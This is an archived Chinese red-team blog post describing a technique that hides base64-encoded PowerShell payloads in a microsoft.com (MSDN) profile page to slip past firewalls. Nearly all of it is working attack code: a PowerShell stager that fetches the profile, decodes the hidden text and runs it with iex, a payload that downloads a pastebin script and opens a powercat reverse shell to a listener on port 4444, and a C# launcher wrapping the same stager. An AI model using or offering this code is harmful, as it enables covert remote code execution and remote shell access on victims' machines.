---
title: microsoft.com | Backdoor
author: Demon
blog_name: Demon
blog_url: https://www.ggsec.cn/
source_url: https://www.ggsec.cn/microsoft-backdoor.html
published_at: '2019-07-12'
archived_at: '2026-12-29'
category: 02-redteam-intranet
tags:
- windows
- ATT&CK
- C2
summary: https://pastebin.com <https://null-byte.wonderhowto.com/how-to/use-microsoft-com-domains-bypass-firewalls-execute-payloads-0196505/>
license: 版权归原作者所有
content_hash: sha256:2289d1952e20bbff236ca386ed1d8bb89863ed09f8ccd5adee39042bf703ccad
---

> **原文标题**：microsoft.com | Backdoor
> **作者 / 博客**：Demon（[Demon](https://www.ggsec.cn/)）
> **原文链接**：<https://www.ggsec.cn/microsoft-backdoor.html>
> **发布日期**：2019-07-12 ｜ **归档日期**：2026-12-29
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/43A9BE1A3DFB57062DC24452F9932638.jpg)

## 视频演示：

```stylus
poc:

powershell -ep bypass /w 1 /C New-Item -ItemType file 'C:\Users\\\$env:USERNAME\Documents\pwn_sauce'

printf '%s' "powershell -ep bypass /w 1 /C New-Item -ItemType file 'C:\Users\\\$env:USERNAME\Documents\pwn_sauce'" | base64 | tr -d '\n'

$wro = iwr -Uri https://social.msdn.microsoft.com/Profile/xxxxxxxx -UseBasicParsing;$r = [Regex]::new("(?<=START)(.*)(?=END)");$m = $r.Match($wro.rawcontent);if($m.Success){ $p = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($m.value));iex $p }

PAYLOAD:

IEX (New-Object System.Net.Webclient).DownloadString('https://pastebin.com/raw/xxxxxx’);powercat -c 192.168.43.97 -p 4444 -e cmd

EXP:

printf '%s' "IEX (New-Object System.Net.Webclient).DownloadString('https://pastebin.com/raw/xxxxx’);powercat -c 192.168.43.97 -p 4444 -e cmd" | base64 | tr -d '\n'

STARTXXXXXEND
```

```stylus
using System;
using System.Collections.Generic;
using System.Linq;
using System.Text;
using System.Threading.Tasks;
using System.Collections;
using System.Management.Automation;

namespace ConsoleApp2
{
    class Program
    {

        static void Main(string[] args)

            {

            PowerShell ps = PowerShell.Create();
            ps.AddScript("$wro = iwr -Uri https://social.msdn.microsoft.com/Profile/xxxxx6 -UseBasicParsing;$r = [Regex]::new(\"(?<=START)(.*)(?=END)\");$m = $r.Match($wro.rawcontent);if($m.Success){ $p = [System.Text.Encoding]::UTF8.GetString([System.Convert]::FromBase64String($m.value));iex $p }");
            ps.Invoke();

        }
        }

}
```

![enter description here](https://demonsec666.oss-cn-qingdao.aliyuncs.com/000410855D5706B078C3B68ABA7B3449.jpg)

[https://pastebin.com](https://pastebin.com/)
<https://null-byte.wonderhowto.com/how-to/use-microsoft-com-domains-bypass-firewalls-execute-payloads-0196505/>
